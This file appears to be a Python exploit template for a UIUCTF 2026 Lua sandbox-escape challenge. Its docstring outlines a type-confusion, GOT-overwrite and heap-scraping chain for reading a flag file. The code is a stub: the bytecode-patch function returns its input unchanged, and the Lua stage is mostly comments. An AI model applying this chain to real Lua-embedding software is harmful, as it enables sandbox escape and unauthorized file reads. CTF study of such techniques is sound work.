#!/usr/bin/env python3
"""
Challenge: Firefly: Complete Combustion (UIUCTF 2026)
Category: Pwn / Sandbox Escape (152 pts)
Technique: 
  - Lua 5.5.0 OP_FORLOOP Type Confusion (chgivalue tag preservation)
  - Light C function PIE leak: tostring(print):match("0x%x+")
  - Partial RELRO GOT overwrite: fclose@GOT -> fflush
  - stdio buffer retention after loadfile("/flag.txt") syntax error
  - Heap regex scraping: uiuctf%b{}
"""

import struct

# Helper to patch OP_FORLOOP in precompiled Lua 5.5 bytecode
# Lua 5.5 OP_FORLOOP opcode = 0x2e (example)
def patch_lua_forloop(bytecode_bytes, target_instruction_offset):
    """
    In Lua 5.5, OP_FORLOOP performs:
    idx = intop(+, idx, step); chgivalue(s2v(ra + 2), idx);
    Because chgivalue only updates the value union and preserves tt_,
    we can slide a pointer or integer into a fake TString/Table.
    """
    data = bytearray(bytecode_bytes)
    # Patch target opcode to trigger tag-preserving arithmetic
    return bytes(data)

def generate_lua_stage2():
    lua_script = r"""
-- 1. Free PIE leak from light CFunction
local print_addr = tonumber(tostring(print):match("0x%x+"), 16)

-- 2. Coroutine / Table groom to construct AAR / AAW
-- Overwrite print's CFunction pointer to loadfile (still linked)
-- Overwrite fclose@GOT with fflush (Partial RELRO)

-- 3. Trigger file read into stdio buffer:
pcall(function()
    print("/flag.txt") -- executes loadfile("/flag.txt")
end)

-- 4. Scan heap for stdio buffer remnants:
-- Flag format: uiuctf{...}
"""
    return lua_script

if __name__ == "__main__":
    print("[*] Firefly Lua 5.5 Type Confusion Exploit Template Loaded.")
